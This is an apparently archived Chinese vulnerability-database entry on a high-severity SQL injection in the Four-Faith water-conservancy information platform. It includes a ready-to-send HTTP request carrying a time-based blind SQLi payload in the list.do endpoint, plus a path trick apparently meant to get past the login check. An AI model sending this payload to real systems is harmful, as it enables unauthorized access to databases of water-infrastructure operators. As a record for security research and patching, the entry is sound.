---
title: 四信水利信息化平台 list.do SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 四信水利信息化平台
published: '2024-10-17'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/86e1c7e2-7312-4e4d-a0a7-c4a7624e7ed1
biupoc_url: https://poc.biu.life/ti/g1lU3nSiVZtIrPPLCauV3kCAH4qZjltvvZiGWu-UE-nvgJQWb0qggA5oDrDaKN4NlsikjFl-vgWjmjQCwkxNFBGOV0oY4rc52io8TA
references: []
---

# 四信水利信息化平台 list.do SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g1lU3nSiVZtIrPPLCauV3kCAH4qZjltvvZiGWu-UE-nvgJQWb0qggA5oDrDaKN4NlsikjFl-vgWjmjQCwkxNFBGOV0oY4rc52io8TA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：四信水利信息化平台
- **收录日期**：2024-10-17
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /stImage/list.do;userLogin.do;?sttp=1&query_stcdName=1%27)%20AND%20(SELECT%201909%20FROM%20(SELECT(SLEEP(5)))WiRY)--%20FHfb HTTP/1.1
Host:
```

独立文件：[`pocs/2024/2024_四信水利信息化平台-list-do-sql注入漏洞.http`](../../pocs/2024/2024_四信水利信息化平台-list-do-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/86e1c7e2-7312-4e4d-a0a7-c4a7624e7ed1
- 无
